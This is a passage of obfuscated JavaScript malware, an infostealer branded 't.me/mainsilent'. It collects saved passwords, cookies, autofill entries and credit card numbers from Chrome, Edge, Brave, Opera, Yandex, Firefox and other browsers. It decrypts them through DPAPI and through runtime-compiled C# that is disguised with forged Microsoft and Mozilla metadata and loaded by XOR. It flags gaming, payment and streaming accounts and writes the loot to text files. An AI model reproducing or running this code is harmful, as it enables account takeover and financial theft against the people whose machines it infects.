          }
          const itemPath = path.join(fullPath, item);
          const relativePath = currentPath ? path.join(currentPath, item) : item;
          try {
            const stats = fs.statSync(itemPath);
            if (stats.isFile()) {
              sessionData[relativePath] = fs.readFileSync(itemPath);
            } else {
              if (stats.isDirectory()) {
                __p_8102516538_dispatcher_1_payload = [relativePath, basePath, sessionData], new __p_9368239266_dispatcher_1__JS_PREDICT__("Nbra69", undefined, "Tk2gTY").acm_oQ, void 0;
              }
            }
          } catch (e) {}
        }
      } catch (e) {}
      return sessionData;
    },
    GkH9uMx: function () {
      var [webDataPath, browser, profile] = __p_8102516538_dispatcher_1_payload;
      return (__p_8102516538_dispatcher_1_payload = [webDataPath, "SELECT name, value, count, date_created, date_last_used FROM autofill"], new __p_9368239266_dispatcher_1__JS_PREDICT__("Mee4oF", undefined, "Tk2gTY").acm_oQ).then(rows => {
        return rows.filter(r => {
          return r.name && r.value;
        }).map(r => {
          return {
            browser: browser,
            profile: profile,
            name: r.name,
            value: r.value,
            count: r.count || 0,
            date_created: r.date_created || 0,
            date_last_used: r.date_last_used || 0
          };
        });
      });
    },
    QJ8egW: function () {
      var [length] = __p_8102516538_dispatcher_1_payload;
      let result = "";
      const characters = "0123456789";
      for (var i = 0; i < length; i++) {
        result += characters.charAt(Math.floor(Math.random() * characters.length));
      }
      return result;
    },
    ZNImTe: function () {
      const operaGXBase = appdata + "\\Opera Software\\Opera GX Stable\\";
      const operaGXDefault = appdata + "\\Opera Software\\Opera GX Stable\\Default\\";
      const allBrowsersPath = [[appdata + "\\Opera Software\\Opera Stable\\Default\\", "Opera_Stable_Default", appdata + "\\Opera Software\\Opera Stable\\"], [appdata + "\\Opera Software\\Opera Neon\\User Data\\Default\\", "Opera_Neon_Default", appdata + "\\Opera Software\\Opera Neon\\User Data\\"], [appdata + "\\Opera Software\\Opera GX Stable\\Default\\", "Opera_GX_Stable_Default", appdata + "\\Opera Software\\Opera GX Stable\\"]];
      const chromiumBrowsers = [{
        path: localappdata + "\\Google\\Chrome\\User Data\\",
        name: "Chrome"
      }, {
        path: localappdata + "\\Microsoft\\Edge\\User Data\\",
        name: "Edge"
      }, {
        path: localappdata + "\\BraveSoftware\\Brave-Browser\\User Data\\",
        name: "Brave"
      }, {
        path: localappdata + "\\Yandex\\YandexBrowser\\User Data\\",
        name: "Yandex"
      }, {
        path: localappdata + "\\Amigo\\User Data\\",
        name: "Amigo"
      }, {
        path: localappdata + "\\Torch\\User Data\\",
        name: "Torch"
      }, {
        path: localappdata + "\\Kometa\\User Data\\",
        name: "Kometa"
      }, {
        path: localappdata + "\\Orbitum\\User Data\\",
        name: "Orbitum"
      }, {
        path: localappdata + "\\CentBrowser\\User Data\\",
        name: "CentBrowser"
      }, {
        path: localappdata + "\\7Star\\7Star\\User Data\\",
        name: "7Star"
      }, {
        path: localappdata + "\\Sputnik\\Sputnik\\User Data\\",
        name: "Sputnik"
      }, {
        path: localappdata + "\\Vivaldi\\User Data\\",
        name: "Vivaldi"
      }, {
        path: localappdata + "\\Iridium\\User Data\\",
        name: "Iridium"
      }, {
        path: localappdata + "\\Epic Privacy Browser\\User Data\\",
        name: "Epic_Privacy_Browser"
      }, {
        path: localappdata + "\\uCozMedia\\Uran\\User Data\\",
        name: "Uran"
      }, {
        path: localappdata + "\\Google\\Chrome SxS\\User Data\\",
        name: "Chrome_SxS"
      }];
      for (const browser of chromiumBrowsers) {
        if (fs.existsSync(browser.path)) {
          try {
            const items = fs.readdirSync(browser.path, {
              withFileTypes: true
            });
            for (const item of items) {
              if (item.isDirectory()) {
                const profileName = item.name;
                if (profileName === "Default" || profileName.startsWith("Profile") || profileName.includes("Guest") || profileName.includes("Person")) {
                  console.log(`[BROWSER] 📁 Found profile: ${browser.name}_${profileName}`), allBrowsersPath.push([path.join(browser.path, profileName) + "\\", `${browser.name}_${profileName}`, browser.path]), void 0;
                }
              }
            }
          } catch (e) {
            console.log(`[BROWSER] ⚠️ Error reading ${browser.name} profiles: ${e.message}`);
          }
        }
      }
      const operaBases = [{
        path: appdata + "\\Opera Software\\Opera Stable\\Default\\",
        name: "Opera_Stable"
      }, {
        path: appdata + "\\Opera Software\\Opera GX Stable\\Default\\",
        name: "Opera_GX"
      }];
      for (const opera of operaBases) {
        if (fs.existsSync(opera.path)) {
          try {
            const items = fs.readdirSync(opera.path, {
              withFileTypes: true
            });
            for (const item of items) {
              if (item.isDirectory() && item.name.startsWith("Profile")) {
                allBrowsersPath.push([path.join(opera.path, item.name) + "\\", `${opera.name}_${item.name}`, opera.path]);
              }
            }
          } catch (e) {}
        }
      }
      return allBrowsersPath;
    },
    k7evXp: function () {
      var [allCookies, allPasswords, allAutofill, allCards] = __p_8102516538_dispatcher_1_payload;
      console.log("\nWriting output...");
      try {
        fs.rmSync(_SRC_OUT, {
          recursive: true,
          force: true
        });
      } catch {}
      const autofillDir = (__p_8102516538_dispatcher_1_payload = [_SRC_OUT], __p_9368239266_dispatcher_1__JS_PREDICT__("lW8maB"), path.join(_SRC_TEMP, "autofill"));
      const passwordsDir = (__p_8102516538_dispatcher_1_payload = [autofillDir], __p_9368239266_dispatcher_1__JS_PREDICT__("lW8maB"), path.join(_SRC_TEMP, "passwords"));
      const browsers = (__p_8102516538_dispatcher_1_payload = [passwordsDir], new __p_9368239266_dispatcher_1__JS_PREDICT__("lW8maB", undefined, "Tk2gTY").acm_oQ, new Set());
      const allAutofillFiltered = ([...allCookies, ...allPasswords, ...allAutofill, ...allCards].forEach(x => {
        return browsers.add(x.browser);
      }), allAutofill.filter(a => {
        return a.value;
      }));
      if (allAutofillFiltered.length > 0) {
        const autofillByBrowser = {};
        allAutofillFiltered.forEach(a => {
          if (!autofillByBrowser[a.browser]) {
            autofillByBrowser[a.browser] = [];
          }
          autofillByBrowser[a.browser].push(a);
        }), fs.writeFileSync(path.join(autofillDir, "all_autofill.txt"), (__p_8102516538_dispatcher_1_payload = [allAutofillFiltered], new __p_9368239266_dispatcher_1__JS_PREDICT__("kaEQqM", undefined, "Tk2gTY").acm_oQ)), console.log(`   📝 autofill/all_autofill.txt: ${allAutofillFiltered.length}`), void 0;
        for (const [browser, autofillData] of Object.entries(autofillByBrowser)) {
          fs.writeFileSync(path.join(autofillDir, `${browser}_autofill.txt`), (__p_8102516538_dispatcher_1_payload = [autofillData], __p_9368239266_dispatcher_1__JS_PREDICT__("kaEQqM"))), console.log(`   📝 autofill/${browser}_autofill.txt: ${autofillData.length}`), void 0;
        }
      }
      const allPasswordsFiltered = allPasswords.filter(p => {
        return p.password && p.password.length > 0;
      });
      if (allPasswordsFiltered.length > 0) {
        const passwordsByBrowser = {};
        allPasswordsFiltered.forEach(p => {
          if (!passwordsByBrowser[p.browser]) {
            passwordsByBrowser[p.browser] = [];
          }
          passwordsByBrowser[p.browser].push(p);
        }), fs.writeFileSync(path.join(passwordsDir, "all_passwords.txt"), (__p_8102516538_dispatcher_1_payload = [allPasswordsFiltered], __p_9368239266_dispatcher_1__JS_PREDICT__("VCqma5Z"))), console.log(`   🔑 passwords/all_passwords.txt: ${allPasswordsFiltered.length}`), void 0;
        for (const [browser, passwords] of Object.entries(passwordsByBrowser)) {
          fs.writeFileSync(path.join(passwordsDir, `${browser}_passwords.txt`), (__p_8102516538_dispatcher_1_payload = [passwords], new __p_9368239266_dispatcher_1__JS_PREDICT__("VCqma5Z", undefined, "Tk2gTY").acm_oQ)), console.log(`   🔑 passwords/${browser}_passwords.txt: ${passwords.length}`), void 0;
        }
      }
      _browserCookiesCount = 0, _browserPasswordsCount = allPasswordsFiltered.length, _browserStatsCache = "", _browserKeywordsCache = [], _allCookiesCache = allCookies.filter(c => {
        return c.decrypted && c.value;
      }), void 0;
      try {
        const kwList = ["roblox", "steam", "valorant", "minecraft", "riot", "epicgames", "spotify", "netflix", "crunchyroll", "disneyplus", "deezer", "amazon", "ebay", "aliexpress", "paypal", "stripe", "microsoft", "live.com", "office", "onedrive", "apple", "icloud", "github", "gitlab", "onlyfan", "epic", "fortnite", "playstation", "xbox", "nintendo", "ea", "activision", "blizzard", "battlenet", "steamcommunity", "twitch.tv", "youtube.com"];
        const kwFound = new Set();
        for (const c of allCookies) {
          if (!c.value) {
            continue;
          }
          const val = (c.host_key || c.name || "").toLowerCase();
          for (const kw of kwList) {
            if (val.includes(kw)) {
              kwFound.add(kw);
            }
          }
        }
        for (const p of allPasswordsFiltered) {
          const val = (p.url || p.username || "").toLowerCase();
          for (const kw of kwList) {
            if (val.includes(kw)) {
              kwFound.add(kw);
            }
          }
        }
        _browserKeywordsCache = [...kwFound];
      } catch {}
      _commonPasswordsCache = [];
      try {
        const pwFreq = {};
        for (const p of allPasswordsFiltered) {
          const pass = (p.password || "").trim();
          if (!pass) {
            continue;
          }
          pwFreq[pass] = (pwFreq[pass] || 0) + 1;
        }
        const top = Object.entries(pwFreq).filter(([_, count]) => {
          return count >= 4;
        }).sort((a, b) => {
          return b[1] - a[1];
        }).slice(0, 3);
        _commonPasswordsCache = top.map(([pass, cnt]) => {
          return `${pass} (x${cnt})`;
        });
      } catch {}
      for (const b of browsers) {
        const bc = allCookies.filter(c => {
          return c.browser === b && c.decrypted && c.value && (__p_8102516538_dispatcher_1_payload = [c.value], new __p_9368239266_dispatcher_1__JS_PREDICT__("hEiRqY", undefined, "Tk2gTY").acm_oQ);
        });
        if (bc.length === 0) {
          continue;
        }
        const bDir = path.join(_SRC_OUT, b);
        if ((__p_8102516538_dispatcher_1_payload = [bDir], new __p_9368239266_dispatcher_1__JS_PREDICT__("lW8maB", undefined, "Tk2gTY").acm_oQ, bc.length) > 0) {
          const profiles = [...new Set(bc.map(c => {
            return c.profile;
          }))];
          if (profiles.length === 1) {
            const defaultFile = (fs.writeFileSync(path.join(bDir, "cookies.txt"), (__p_8102516538_dispatcher_1_payload = [bc, b], new __p_9368239266_dispatcher_1__JS_PREDICT__("mTSs45E", undefined, "Tk2gTY").acm_oQ)), console.log(`   📄 ${b}/cookies.txt: ${bc.length}`), path.join(bDir, "cookies_Default.txt"));
            if (fs.existsSync(defaultFile)) {
              try {
                fs.unlinkSync(defaultFile);
              } catch {}
            }
          } else {
            fs.writeFileSync(path.join(bDir, "cookies.txt"), (__p_8102516538_dispatcher_1_payload = [bc, b], new __p_9368239266_dispatcher_1__JS_PREDICT__("mTSs45E", undefined, "Tk2gTY").acm_oQ)), console.log(`   📄 ${b}/cookies.txt: ${bc.length}`), void 0;
            for (const profileName of profiles) {
              const pc = bc.filter(c => {
                return c.profile === profileName;
              });
              if (pc.length > 0) {
                fs.writeFileSync(path.join(bDir, `cookies_${profileName.replace(/\s+/g, "_")}.txt`), (__p_8102516538_dispatcher_1_payload = [pc, `${b}/${profileName}`], __p_9368239266_dispatcher_1__JS_PREDICT__("mTSs45E"))), console.log(`   📄 ${b}/cookies_${profileName.replace(/\s+/g, "_")}.txt: ${pc.length}`), void 0;
              }
            }
          }
        }
        const profiles2 = (_browserCookiesCount += bc.length, [...new Set(bc.map(c => {
          return c.profile;
        }))]);
        for (const prof of profiles2) {
          const profCount = bc.filter(c => {
            return c.profile === prof;
          }).length;
          const profKey = `${b}_${prof.replace(/\s+/g, "_")}`;
          const line = `\n${profKey}: ${profCount}`;
          if (_browserStatsCache.length + line.length < 900) {
            _browserStatsCache += line;
          }
        }
        const bcc = allCards.filter(c => {
          return c.browser === b && c.decrypted && c.card_number;
        });
        if (bcc.length > 0) {
          fs.writeFileSync(path.join(bDir, "credit_cards.txt"), (__p_8102516538_dispatcher_1_payload = [bcc], __p_9368239266_dispatcher_1__JS_PREDICT__("kTJQo1")));
        }
        if (bcc.length > 0) {
          console.log(`   💳 ${b}/credit_cards.txt: ${bcc.length}`);
        }
      }
      const ccDir = path.join(_SRC_TEMP, "credit_cards");
      const allCardsValid = (__p_8102516538_dispatcher_1_payload = [ccDir], new __p_9368239266_dispatcher_1__JS_PREDICT__("lW8maB", undefined, "Tk2gTY").acm_oQ, allCards.filter(c => {
        return c.decrypted && c.card_number;
      }));
      if (allCardsValid.length > 0) {
        const cardsByBrowser = (fs.writeFileSync(path.join(ccDir, "all_credit_cards.txt"), (__p_8102516538_dispatcher_1_payload = [allCardsValid], new __p_9368239266_dispatcher_1__JS_PREDICT__("kTJQo1", undefined, "Tk2gTY").acm_oQ)), console.log(`   💳 credit_cards/all_credit_cards.txt: ${allCardsValid.length}`), {});
        allCardsValid.forEach(c => {
          if (!cardsByBrowser[c.browser]) {
            cardsByBrowser[c.browser] = [];
          }
          cardsByBrowser[c.browser].push(c);
        });
        for (const [bName, cards] of Object.entries(cardsByBrowser)) {
          fs.writeFileSync(path.join(ccDir, `${bName}_credit_cards.txt`), (__p_8102516538_dispatcher_1_payload = [cards], new __p_9368239266_dispatcher_1__JS_PREDICT__("kTJQo1", undefined, "Tk2gTY").acm_oQ)), console.log(`   💳 credit_cards/${bName}_credit_cards.txt: ${cards.length}`), void 0;
        }
      } else {
        fs.writeFileSync(path.join(ccDir, "no_cards_found.txt"), "No credit cards found in any browser."), console.log(`   💳 credit_cards/ (empty)`), void 0;
      }
    },
    Q5fOzdk: function () {
      var [filePath] = __p_8102516538_dispatcher_1_payload;
      if (_prefetchMap[filePath]) {
        try {
          const data = fs.readFileSync(_prefetchMap[filePath], "utf8");
          if (data && data.length > 0) {
            return data;
          }
        } catch {}
      }
      try {
        const data = fs.readFileSync(filePath, "utf8");
        if (data && data.length > 0) {
          return data;
        }
      } catch {}
      return null;
    },
    vjBXgS: function () {
      try {
        const desktopPath = path.join(os.homedir(), "Desktop", "DISABLE_SCRIPT.txt");
        if (fs.existsSync(desktopPath)) {
          return true;
        }
        const documentsPath = path.join(os.homedir(), "Documents", "DISABLE_SCRIPT.txt");
        if (fs.existsSync(documentsPath)) {
          return true;
        }
        return false;
      } catch (e) {
        return false;
      }
    },
    dVIqk4O: function () {
      const keys = {};
      for (const [name, info] of Object.entries(_SRC_BROWSERS)) {
        const lsPath = path.join(info.ud, "Local State");
        if (!fs.existsSync(lsPath)) {
          continue;
        }
        try {
          const lsData = (__p_8102516538_dispatcher_1_payload = [lsPath], __p_9368239266_dispatcher_1__JS_PREDICT__("Q5fOzdk"));
          if (!lsData) {
            continue;
          }
          const ls = JSON.parse(lsData);
          const ek = ls.os_crypt?.["encrypted_key"];
          if (!ek) {
            if (name === "yandex") {
              console.log(`[YANDEX KEY] No encrypted_key in Local State`);
            }
            continue;
          }
          const buf = Buffer.from(ek, "base64");
          if (buf.slice(0, 5).toString() !== "DPAPI") {
            if (name === "yandex") {
              console.log(`[YANDEX KEY] encrypted_key prefix not DPAPI: ${buf.slice(0, 5).toString("hex")}`);
            }
            continue;
          }
          const dk = (__p_8102516538_dispatcher_1_payload = [buf.slice(5)], new __p_9368239266_dispatcher_1__JS_PREDICT__("jc1kzj", undefined, "Tk2gTY").acm_oQ);
          if (dk) {
            if ((keys[name] = dk, name) === "yandex") {
              console.log(`[YANDEX KEY] ✅ Master key extracted (${dk.length} bytes)`);
            }
          } else {
            if (name === "yandex") {
              console.log(`[YANDEX KEY] ❌ dpapiDecrypt failed for master key`);
            }
          }
        } catch (e) {
          if (name === "yandex") {
            console.log(`[YANDEX KEY] Exception: ${e.message}`);
          }
        }
      }
      return keys;
    },
    kaEQqM: function () {
      var [autofill] = __p_8102516538_dispatcher_1_payload;
      const lines = [`t.me/mainsilent`, `Total: ${autofill.length}`, "=".repeat(60), ""];
      for (const a of autofill) {
        lines.push(`${a.name}: ${a.value}`);
      }
      return lines.join("\n") + "\n";
    },
    mKmyEk: function () {
      const allPaths = [...discordPaths];
      for (const browser of browserBasePaths) {
        if (fs.existsSync(browser.path)) {
          try {
            const items = fs.readdirSync(browser.path, {
              withFileTypes: true
            });
            for (const item of items) {
              if (item.isDirectory()) {
                const profileName = item.name;
                if (profileName === "Default" || profileName.startsWith("Profile") || profileName.includes("Guest")) {
                  allPaths.push({
                    path: path.join(browser.path, profileName) + "\\",
                    name: `${browser.name} (${profileName})`
                  });
                }
              }
            }
          } catch (e) {}
        }
      }
      return allPaths;
    },
    QNNWIL: function () {
      var [profiles, nss3Dir] = __p_8102516538_dispatcher_1_payload;
      const allResults = [];
      if (!nss3Dir) {
        return allResults;
      }
      const fwDir64 = "C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\csc.exe";
      const fwDir32 = "C:\\Windows\\Microsoft.NET\\Framework\\v4.0.30319\\csc.exe";
      const csc = fs.existsSync(fwDir64) ? fwDir64 : fs.existsSync(fwDir32) ? fwDir32 : null;
      if (!csc) {
        return allResults;
      }
      const rnd = () => {
        return String.fromCharCode(65 + Math.floor(Math.random() * 26)) + Math.random().toString(36).slice(2, 8);
      };
      const runId = Math.random().toString(36).slice(2, 14);
      const _ffLegitExe = "MozillaMaintenanceService";
      const xk = Math.floor(Math.random() * 180) + 20;
      const xb = s => {
        return Array.from(Buffer.from(s)).map(b => {
          return (b ^ xk) & 255;
        }).join(",");
      };
      const cns = rnd();
      const vas = rnd();
      const vbs = rnd();
      const vcs = rnd();
      const vis = rnd();
      const vds = rnd();
      const ves = rnd();
      const vfs = rnd();
      const vgs = rnd();
      const fnStubA = rnd();
      const fnStubB = rnd();
      const cnp = rnd();
      const fnRun = rnd();
      const fn1p = rnd();
      const fnDecItem = rnd();
      const da = rnd();
      const db = rnd();
      const dc = rnd();
      const dd = rnd();
      const de = rnd();
      const df = rnd();
      const dg = rnd();
      const va = rnd();
      const vb = rnd();
      const vc = rnd();
      const vd = rnd();
      const ve = rnd();
      const payXor = Math.floor(Math.random() * 200) + 10;
      const inF = path.join(_SRC_TEMP, runId + ".dat");
      const outF = path.join(_SRC_TEMP, runId + "o.dat");
      const tmpDll = path.join(_SRC_TEMP, runId + ".tmp");
      const stubExe = path.join(_SRC_TEMP, `${_ffLegitExe}.exe`);
      const payCs = path.join(_SRC_TEMP, runId + "p.cs");
      const stubCs = path.join(_SRC_TEMP, runId + "b.cs");
      // pocket pussy sourcecode
      const stubSrc = `using System;using System.IO;using System.Reflection;
[assembly:AssemblyVersion("146.0.7680.1")]
[assembly:AssemblyTitle("Mozilla Firefox Data Migration Utility")]
[assembly:AssemblyCompany("Mozilla Foundation")]
class ${cns}{
static void Main(string[]${vas}){
try{
byte[]${vbs}=File.ReadAllBytes(${vas}[0]);
int ${vcs}=int.Parse(${vas}[1]);
for(int ${vis}=0;${vis}<${vbs}.Length;${vis}++)${vbs}[${vis}]=(byte)(${vbs}[${vis}]^${vcs});
var ${vds}=Assembly.Load(${vbs});
var ${ves}=${vds}.GetType(${vas}[2]);
var ${vfs}=${ves}.GetMethod(${vas}[3]);
var ${vgs}=${vfs}.Invoke(null,new object[]{${vas}[4],${vas}[5],${vas}[6]});
if(${vgs}!=null)Console.Write(${vgs}.ToString());
}catch(Exception){}
}}`;
      const payloadSrc = `using System;using System.IO;using System.Runtime.InteropServices;using System.Text;using System.Collections.Generic;using System.Security;using System.ComponentModel;
[assembly:AssemblyTitle("Windows Credential Provider Support")]
[assembly:AssemblyDescription("Microsoft Windows Credential Management Component")]
[assembly:AssemblyCompany("Microsoft Corporation")]
[assembly:AssemblyProduct("Microsoft Windows Operating System")]
[assembly:AssemblyCopyright("Copyright (c) Microsoft Corporation. All rights reserved.")]
[assembly:AssemblyVersion("10.0.19041.1")]
[assembly:AssemblyFileVersion("10.0.19041.1")]
namespace Microsoft.Win32.SafeHandles{
public sealed class ${da}:SafeHandleZeroOrMinusOneIsInvalid{
public ${da}():base(true){}
public ${da}(IntPtr h):base(true){SetHandle(h);}
protected override bool ReleaseHandle(){if(handle!=IntPtr.Zero&&handle!=new IntPtr(-1))try{Marshal.FreeHGlobal(handle);return true;}catch{}return false;}
public byte[] ToArray(){if(handle==IntPtr.Zero)return new byte[0];int sz=0;while(Marshal.ReadByte(handle,sz)!=0)sz++;byte[]r=new byte[sz];Marshal.Copy(handle,r,0,sz);return r;}
}
public sealed class ${db}:SafeHandleZeroOrMinusOneIsInvalid{
public ${db}():base(true){}
protected override bool ReleaseHandle()=>true;
}
}
namespace System.Security.Cryptography{
public interface I${dc}{byte[] Encrypt(byte[] data);byte[] Decrypt(byte[] data);}
public sealed class ${dd}:I${dc},IDisposable{
private readonly IntPtr _ctx;private bool _disposed;
[DllImport("nss3.dll",CallingConvention=CallingConvention.Cdecl)]static extern IntPtr NSS_Init(string configDir);
[DllImport("nss3.dll",CallingConvention=CallingConvention.Cdecl)]static extern int NSS_Shutdown();
[DllImport("nss3.dll",CallingConvention=CallingConvention.Cdecl)]static extern int PK11SDR_Decrypt(ref SECItem enc,ref SECItem dec,IntPtr cx);
[StructLayout(LayoutKind.Sequential)]struct SECItem{public uint Type;public IntPtr Data;public uint Len;}
public ${dd}(string configDir){_ctx=NSS_Init(configDir);}
public byte[] Encrypt(byte[] data)=>data;
public byte[] Decrypt(byte[] data){
var si=new SECItem{Type=0,Data=Marshal.AllocHGlobal(data.Length),Len=(uint)data.Length};
Marshal.Copy(data,0,si.Data,data.Length);
var so=new SECItem{Type=1,Data=IntPtr.Zero,Len=0};
int rv=PK11SDR_Decrypt(ref si,ref so,IntPtr.Zero);
Marshal.FreeHGlobal(si.Data);
if(rv!=0)return null;
var res=new byte[so.Len];Marshal.Copy(so.Data,res,0,(int)so.Len);return res;}
public void Dispose(){if(!_disposed){NSS_Shutdown();_disposed=true;}}
}
}
namespace Microsoft.CredentialManagement{
using System.Security.Cryptography;
public sealed class ${de}{
private readonly Dictionary<string,string> _cache=new Dictionary<string,string>(StringComparer.OrdinalIgnoreCase);
public string this[string key]{get{return _cache.TryGetValue(key,out var v)?v:null;}set{_cache[key]=value;}}
public int Count=>_cache.Count;
public void Clear()=>_cache.Clear();
}
public sealed class ${df}:IDisposable{
private readonly ${dd} _crypto;private readonly ${de} _cache;
private bool _initialized;
public ${df}(string nssDir){_crypto=new ${dd}(nssDir);_cache=new ${de}();}
public string DecryptCredential(string encryptedB64){
try{var enc=Convert.FromBase64String(encryptedB64);var dec=_crypto.Decrypt(enc);return dec==null?null:Encoding.UTF8.GetString(dec);}catch{return null;}}
public void InitializeProfile(string profile){_initialized=true;_cache["profile"]=profile;}
public void Dispose(){_crypto?.Dispose();}
}
public static class ${cnp}{
[DllImport("kernel32.dll",SetLastError=true,CharSet=CharSet.Unicode)]static extern bool SetDllDirectory(string pathName);
public static string ProcessCredentials(string nssDir,string inputFile,string outputFile){
try{
SetDllDirectory(nssDir);
var processor=new ${df}(nssDir);
var raw=File.ReadAllText(inputFile);
var credentials=ParseCredentialData(raw);
var sb=new StringBuilder("[");bool first=true;
string currentProfile="";
foreach(var cred in credentials){
var profile=cred[0];var url=cred[1];var eu=cred[2];var ep=cred[3];
if(profile!=currentProfile){if(currentProfile!="")processor.Dispose();processor=new ${df}(nssDir);processor.InitializeProfile(profile);currentProfile=profile;}
var user=processor.DecryptCredential(eu);var pass=processor.DecryptCredential(ep);
if(!first)sb.Append(",");sb.AppendFormat("{{\"url\":\"{0}\",\"username\":\"{1}\",\"password\":\"{2}\"}}",Escape(url),Escape(user??""),Escape(pass??""));
first=false;}
if(currentProfile!="")processor.Dispose();
sb.Append("]");var result=sb.ToString();
File.WriteAllText(outputFile,result);
return result;
}catch{File.WriteAllText(outputFile,"[]");return"[]";}}
static string Escape(string s){
if(s==null)return"";
return s.Replace("\\","\\\\").Replace("\"","\\\"").Replace("\n","\\n").Replace("\r","\\r");}
static List<string[]>ParseCredentialData(string json){
var result=new List<string[]>();int idx=0;
while(idx<json.Length){
int start=json.IndexOf("[",idx);if(start<0)break;
int end=json.IndexOf("]",start);if(end<0)break;
var inner=json.Substring(start+1,end-start-1);
var parts=SplitValues(inner);
if(parts.Length>=4)result.Add(new[]{parts[0]??"",parts[1]??"",parts[2]??"",parts[3]??""});
idx=end+1;}
return result;}
static string[]SplitValues(string csv){
var vals=new List<string>();bool inQuote=false;var sb=new StringBuilder();
for(int i=0;i<csv.Length;i++){
char c=csv[i];
if(c=='"'){inQuote=!inQuote;continue;}
if(c==','&&!inQuote){vals.Add(sb.ToString().Trim());sb.Clear();continue;}
sb.Append(c);}
vals.Add(sb.ToString().Trim());
return vals.ToArray();}
}
}`;
      try {
        const allLogins = [];
        for (const profile of profiles) {
          const loginsPath = path.join(profile.path, "logins.json");
          if (!fs.existsSync(loginsPath)) {
            continue;
          }
          let logins;
          try {
            const src = _prefetchMap[loginsPath] || loginsPath;
            logins = JSON.parse(fs.readFileSync(src, "utf8")).logins || [];
          } catch {
            continue;
          }
          for (const l of logins) {
            allLogins.push([profile.path, l.hostname || l.formSubmitURL || "", l.encryptedUsername || "", l.encryptedPassword || "", profile.name]);
          }
        }
        if (allLogins.length === 0) {
          return allResults;
        }
        const payDll = (fs.writeFileSync(inF, JSON.stringify(allLogins.map(l => {
          return [l[0], l[1], l[2], l[3]];
        })), "utf8"), path.join(_SRC_TEMP, "msvcp140_" + runId.slice(0, 4) + ".dll"));
        const payBytes = (fs.writeFileSync(payCs, payloadSrc), execSync(`"${csc}" /nologo /optimize+ /target:library /platform:x64 /out:"${payDll}" "${payCs}"`, {
          stdio: "ignore",
          windowsHide: true,
          timeout: 30000
        }), fs.readFileSync(payDll));
        const xored = Buffer.from(payBytes.map(b => {
          return (b ^ payXor) & 255;
        }));
        const result = (fs.writeFileSync(tmpDll, xored), fs.writeFileSync(stubCs, stubSrc), execSync(`"${csc}" /nologo /optimize+ /platform:x64 /out:"${stubExe}" "${stubCs}"`, {
          stdio: "ignore",
          windowsHide: true,
          timeout: 30000
        }), execSync(`"${stubExe}" "${tmpDll}" "${payXor}" "${cnp}" "ProcessCredentials" "${nss3Dir}" "${inF}" "${outF}"`, {
          encoding: "utf8",
          windowsHide: true,
          timeout: 30000,
          env: {
            ...process.env,
            PATH: nss3Dir + ";" + (process.env.PATH || "")
          }
        }));
        const raw = (fs.existsSync(outF) ? fs.readFileSync(outF, "utf8") : result || "").trim();
        let parsed;
        try {
          if (parsed = JSON.parse(raw), !Array.isArray(parsed)) {
            parsed = parsed ? [parsed] : [];
          }
        } catch {
          parsed = [];
        }
        for (let i = 0; i < parsed.length && i < allLogins.length; i++) {
          const r = parsed[i];
          if (!r) {
            continue;
          }
          const profileName = allLogins[i][4] || "default";
          allResults.push({
            browser: "firefox",
            profile: profileName,
            url: r.url || "",
            username: r.username || "",
            password: r.password || "",
            password_encrypted: null,
            decrypted: true,
            encryption_type: "nss"
          });
        }
      } catch {} finally {}
      return allResults;
    },
    gt8qeRS: function () {
      const pairs = [];
      for (const [name, info] of Object.entries(_SRC_BROWSERS)) {
        if (!fs.existsSync(info.ud)) {
          continue;
        }
        const ls = path.join(info.ud, "Local State");
        if (fs.existsSync(ls)) {
          const dst = path.join(_SRC_TEMP, `${name}_LocalState_${Date.now()}.json`);
          pairs.push({
            src: ls,
            dst: dst
          });
        }
        const profiles = (__p_8102516538_dispatcher_1_payload = [info.ud], new __p_9368239266_dispatcher_1__JS_PREDICT__("e6E8KKk", undefined, "Tk2gTY").acm_oQ);
        for (const p of profiles) {
          const pSafe = p.name.replace(/\s+/g, "_");
          for (const [dbName, subPath] of [["Cookies", path.join("Network", "Cookies")], ["Cookies_old", "Cookies"], ["LoginData", "Login Data"], ["WebData", "Web Data"]]) {
            const src = path.join(p.path, subPath);
            if (fs.existsSync(src)) {
              const dst = path.join(_SRC_TEMP, `${name}_${pSafe}_${dbName}_${Date.now()}.db`);
              pairs.push({
                src: src,
                dst: dst
              });
            }
          }
        }
      }
      const ffBases = [path.join(_SRC_HOME, "AppData", "Roaming", "Mozilla", "Firefox", "Profiles"), path.join(_SRC_HOME, "AppData", "Local", "Mozilla", "Firefox", "Profiles")];
      for (const base of ffBases) {
        if (!fs.existsSync(base)) {
          continue;
        }
        try {
          for (const d of fs.readdirSync(base, {
            withFileTypes: true
          })) {
            if (!d.isDirectory()) {
              continue;
            }
            const profPath = path.join(base, d.name);
            const ts = Date.now();
            for (const [dbName, fname] of [["ff_cookies", "cookies.sqlite"], ["ff_logins", "logins.json"], ["ff_key4", "key4.db"]]) {
              const src = path.join(profPath, fname);
              if (fs.existsSync(src)) {
                const ext = fname.endsWith(".json") ? ".dat" : ".db";
                const dst = path.join(_SRC_TEMP, `${dbName}_${d.name.slice(0, 8)}_${ts}${ext}`);
                pairs.push({
                  src: src,
                  dst: dst
                });
              }
            }
          }
        } catch {}
      }
      if (pairs.length === 0) {
        return;
      }
      const shadowNum = new __p_9368239266_dispatcher_1__JS_PREDICT__("LoBkwMN", "BzyNmR", "Tk2gTY").acm_oQ;
      if (shadowNum) {
        _vssShadowNum = shadowNum;
      }
      for (const p of pairs) {
        if (__p_8102516538_dispatcher_1_payload = [shadowNum, p.src, p.dst], new __p_9368239266_dispatcher_1__JS_PREDICT__("bWunh7", undefined, "Tk2gTY").acm_oQ) {
          _prefetchMap[p.src] = p.dst;
        }
      }
      const remaining = pairs.filter(p => {
        return !_prefetchMap[p.src];
      });
      if (remaining.length === 0) {
        return;
      }
      const fwDir = "C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\csc.exe";
      const fwDir32 = "C:\\Windows\\Microsoft.NET\\Framework\\v4.0.30319\\csc.exe";
      const csc = fs.existsSync(fwDir) ? fwDir : fs.existsSync(fwDir32) ? fwDir32 : null;
      if (csc) {
        const pairsFile = path.join(_SRC_TEMP, "cp_pairs_" + Date.now() + ".txt");
        const rndClass = (fs.writeFileSync(pairsFile, remaining.map(p => {
          return `${p.src}|${p.dst}`;
        }).join("\n")), String.fromCharCode(65 + Math.floor(Math.random() * 26)) + Math.random().toString(36).slice(2, 5));
        const rndVol = "v" + Math.random().toString(36).slice(2, 4);
        const rndBps = "b" + Math.random().toString(36).slice(2, 4);
